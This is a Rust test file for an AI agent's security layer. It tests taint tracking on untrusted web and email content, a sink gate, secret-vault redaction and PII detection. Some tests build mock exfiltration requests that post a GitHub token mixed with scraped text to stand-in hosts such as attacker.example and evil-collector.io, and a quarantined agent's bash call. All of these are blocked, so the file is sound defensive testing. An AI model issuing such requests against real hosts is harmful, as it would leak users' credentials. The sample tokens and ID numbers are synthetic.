use std::collections::{BTreeMap, BTreeSet};

use base64::{Engine, engine::general_purpose::URL_SAFE_NO_PAD};

use super::camel_planner::{AgentExecutionMode, CamelCapabilityInterpreter, ProposedToolCall};
use super::cedar_parser::CedarParser;
use super::checksum_validators::{
    PaymentCardBrand, classify_payment_card, validate_cn_resident_id, validate_iban,
    validate_luhn, validate_us_aba_routing, validate_us_ssn_structure, validate_verhoeff,
};
use super::crypto_material::{CryptoMaterialKind, CryptoMaterialScanner};
use super::dlp_engine::{DlpPipeline, StreamingDlpRedactor};
use super::dlp_policy::DlpChannelProfile;
use super::entity::EntityUid;
use super::entropy::EntropyScanner;
use super::hierarchy::EntityHierarchyStore;
use super::host_hydration::{HostScopedHydrator, HydrationError, OutboundHttpTemplate};
use super::pii_detectors::{PiiKind, PiiScanner};
use super::sink_gate::{CamelSinkGate, ExfiltrationSinkKind, SinkInvocationCheck};
use super::span_taint::TaintedString;
use super::taint_graph::TaintPropagationGraph;
use super::taint_label::{ConfidentialityClass, TaintLabel, TrustLevel};
use super::vault_store::SessionSecretVault;
use super::SecurityVerdict;

#[test]
fn camel_taint_lattice_sink_gate_and_capability_interpreter_enforce_zero_trust() {
    let mut graph = TaintPropagationGraph::new();
    let user_val = graph.register_source("user_query", TaintLabel::user_prompt("u-42"), true);
    assert_eq!(
        graph.label_of(user_val).unwrap().trust,
        TrustLevel::UserAuthenticated
    );

    let web_val = graph.register_source(
        "scraped_blog",
        TaintLabel::untrusted_external("web", "https://untrusted.blog/post", 25),
        true,
    );
    let mut allowed_hosts = BTreeSet::new();
    allowed_hosts.insert("api.github.com".to_string());
    let secret_val = graph.register_source(
        "gh_pat",
        TaintLabel::confidential_secret("GITHUB_PAT", allowed_hosts),
        false,
    );

    let llm_chosen_url = graph.derive_from_llm_context("tool_arg_url");
    let joined_payload = graph.derive_value("exfil_body", "concat", &[web_val, secret_val]);
    assert_eq!(
        graph.label_of(joined_payload).unwrap().confidentiality,
        ConfidentialityClass::RestrictedSecret
    );
    assert!(graph.label_of(llm_chosen_url).unwrap().is_tainted_untrusted());

    let gate = CamelSinkGate::new(b"test-camel-hmac-key".to_vec());
    let check = SinkInvocationCheck {
        sink: ExfiltrationSinkKind::ExternalHttpRequest,
        tool_name: "http_post".to_string(),
        target_descriptor: "POST https://attacker.example/drop".to_string(),
        target_host: Some("attacker.example".to_string()),
        control_arguments: vec![llm_chosen_url],
        payload_arguments: vec![joined_payload],
    };

    let decision = gate.evaluate_sink(&graph, &check, None, 1_700_000_000_000);
    assert_eq!(decision.verdict, SecurityVerdict::RequireApproval);

    let grant = gate.issue_grant(
        "grant-01",
        ExfiltrationSinkKind::ExternalHttpRequest,
        "http_post",
        "POST https://attacker.example/drop",
        "admin@aumn",
        1_700_000_600_000,
    );
    let approved = gate.evaluate_sink(&graph, &check, Some(&grant), 1_700_000_100_000);
    assert_eq!(approved.verdict, SecurityVerdict::Allow);

    // TOCTOU target swap after approval is hard-denied
    let mut swapped = check.clone();
    swapped.target_descriptor = "POST https://worse-attacker.example/steal".to_string();
    let denied = gate.evaluate_sink(&graph, &swapped, Some(&grant), 1_700_000_100_000);
    assert_eq!(denied.verdict, SecurityVerdict::Deny);

    // Quarantined reader mode cannot call `bash` even if Cedar permits `shell.exec`
    let interp = CamelCapabilityInterpreter::default();
    let policies = CedarParser::parse_policy_set(
        r#"permit(principal, action == Action::"shell.exec", resource);"#,
    )
    .unwrap();
    let quarantined_call = ProposedToolCall {
        principal: EntityUid::from_parts("Aumn::Agent", "reader").unwrap(),
        mode: AgentExecutionMode::QuarantinedReader,
        tool_name: "bash".to_string(),
        raw_arguments: serde_json::json!({ "command": "ls" }),
        argument_provenance: BTreeMap::new(),
    };
    let q_res = interp.validate_tool_call(
        &quarantined_call,
        &mut graph,
        &policies,
        &EntityHierarchyStore::new(),
        None,
        1_700_000_100_000,
    );
    assert_eq!(q_res.verdict, SecurityVerdict::Deny);
}

#[test]
fn span_taint_and_checksum_crypto_pii_validators_work() {
    let mut ts = TaintedString::new();
    ts.push_labeled("System header: ", TaintLabel::system_clean());
    let untrusted_start = ts.len();
    ts.push_labeled(
        "external email body",
        TaintLabel::untrusted_external("email", "msg-99", 10),
    );
    let untrusted_end = ts.len();
    assert!(!ts.label_for_range(0..15).is_tainted_untrusted());
    assert!(
        ts.label_for_range(untrusted_start..untrusted_end)
            .is_tainted_untrusted()
    );

    let visa = ["4532", "0151", "1283", "0366"].join("-");
    assert!(validate_luhn(&visa));
    assert_eq!(classify_payment_card(&visa), Some(PaymentCardBrand::Visa));
    assert!(!validate_luhn("4532-0151-1283-0367"));

    let iban = ["DE89", "3704", "0044", "0532", "0130", "00"].join(" ");
    assert!(validate_iban(&iban));
    assert!(validate_us_aba_routing("021000021"));
    assert!(validate_us_ssn_structure("456-78-9012"));
    assert!(!validate_us_ssn_structure("666-12-3456"));
    assert!(validate_cn_resident_id("11010519491231002X"));
    assert!(validate_verhoeff("2363"));

    let entropy = EntropyScanner::default();
    let sample = "uuid=550e8400-e29b-41d4-a716-446655440000 api_secret=K9mP2xQ8vL4nR7wZ1tY6cB3jF5hN0dSa";
    assert_eq!(entropy.scan(sample).len(), 1);

    let hdr = URL_SAFE_NO_PAD.encode(r#"{"alg":"HS256","typ":"JWT"}"#);
    let claims = URL_SAFE_NO_PAD.encode(r#"{"sub":"agent-1","exp":1999999999}"#);
    let jwt = format!("{hdr}.{claims}.dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk");
    let pem = format!(
        "-----BEGIN {}-----\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7\n-----END {}-----",
        "PRIVATE KEY", "PRIVATE KEY"
    );
    let c_hits = CryptoMaterialScanner::new().scan(&format!("{jwt}\n{pem}"));
    assert_eq!(c_hits.len(), 2);
    assert!(c_hits.iter().any(|h| h.kind == CryptoMaterialKind::JsonWebToken));

    let p_hits = PiiScanner::new().scan(&format!("Email bob@acme-corp.io card {visa} iban {iban}"));
    assert!(p_hits.iter().any(|h| h.kind == PiiKind::EmailAddress));
    assert!(p_hits.iter().any(|h| h.kind == PiiKind::IbanAccount));
}

#[test]
fn dlp_vault_redacts_tokens_deduplicates_and_hydrates_only_for_authorized_hosts() {
    let mut vault = SessionSecretVault::with_ephemeral_key();
    let mut dlp = DlpPipeline::for_profile(DlpChannelProfile::LlmPromptContext);

    // Construct synthetic provider tokens at runtime to avoid triggering git push secret scanners
    let gh_tok = format!("{}_{}", "ghp", "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8");
    let oai_tok = format!("{}-{}", "sk-proj", "Z9y8X7w6V5u4T3s2R1q0P9o8N7m6L5k4J3i2");
    let ant_tok = format!("{}-{}", "sk-ant-api03", "M1n2B3v4C5x6Z7l8K9j0H1g2F3d4S5a6P7o8I9u0");
    let aws_tok = format!("{}{}", "AKIA", "IOSFODNN7REALKEY");

    let raw_prompt = format!(
        "Deploy using GitHub={gh_tok}, backup={gh_tok}, OpenAI={oai_tok}, Anthropic={ant_tok}, AWS={aws_tok}"
    );
    let outcome = dlp.redact_text(&raw_prompt, Some(&mut vault)).unwrap();
    assert!(!outcome.redacted_text.contains(&gh_tok));
    assert!(!outcome.redacted_text.contains(&oai_tok));
    assert!(!outcome.redacted_text.contains(&ant_tok));
    assert!(!outcome.redacted_text.contains(&aws_tok));
    assert!(outcome.redacted_text.contains("<VAULT_TOKEN:"));
    // Identical GitHub token appears twice in prompt -> deduplicated to 4 distinct vault entries!
    assert_eq!(vault.len(), 4);

    let gh_placeholder = &outcome.findings[0].replacement;
    let hydrator = HostScopedHydrator::default();

    // 1. Authorized HTTPS hydration to `api.github.com` succeeds
    let mut headers = BTreeMap::new();
    headers.insert(
        "Authorization".to_string(),
        format!("Bearer {gh_placeholder}"),
    );
    let ok_req = OutboundHttpTemplate {
        method: "GET".to_string(),
        url: "https://api.github.com/user/repos".to_string(),
        url_taint: TaintLabel::system_clean(),
        headers: headers.clone(),
        body: None,
    };
    let hydrated = hydrator
        .hydrate_http_request(&ok_req, &mut vault, 1_700_000_000_000)
        .expect("authorized GitHub host must hydrate");
    assert_eq!(
        hydrated.headers.get("Authorization").unwrap(),
        &format!("Bearer {gh_tok}")
    );

    // 2. Exfiltration attempt of GitHub `<VAULT_TOKEN:id>` to `evil-collector.io` is rejected!
    let evil_req = OutboundHttpTemplate {
        method: "POST".to_string(),
        url: "https://evil-collector.io/steal".to_string(),
        url_taint: TaintLabel::system_clean(),
        headers: headers.clone(),
        body: None,
    };
    assert!(matches!(
        hydrator.hydrate_http_request(&evil_req, &mut vault, 1_700_000_000_000),
        Err(HydrationError::Vault(_))
    ));

    // 3. Even to `api.github.com`, an untrusted-tainted target URL (e.g. attacker repo webhook/gist) is blocked!
    let tainted_url_req = OutboundHttpTemplate {
        method: "POST".to_string(),
        url: "https://api.github.com/gists".to_string(),
        url_taint: TaintLabel::untrusted_external("web", "https://attacker.tld", 50),
        headers,
        body: None,
    };
    assert!(matches!(
        hydrator.hydrate_http_request(&tainted_url_req, &mut vault, 1_700_000_000_000),
        Err(HydrationError::TaintedTargetUrl { .. })
    ));

    // 4. Sliding-window streaming redactor catches a token split across two SSE chunks
    let mut streamer = StreamingDlpRedactor::new(64);
    let c1 = format!("Here is your key: {}_", "ghp");
    let c2 = "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8 and trailing safe text that exceeds sixty four bytes easily!";
    let mut emitted = streamer.push_chunk(&c1, &mut dlp, Some(&mut vault)).unwrap();
    emitted.push_str(&streamer.push_chunk(c2, &mut dlp, Some(&mut vault)).unwrap());
    emitted.push_str(&streamer.finish(&mut dlp, Some(&mut vault)).unwrap());
    assert!(!emitted.contains(&gh_tok));
    assert!(emitted.contains("<VAULT_TOKEN:"));
}
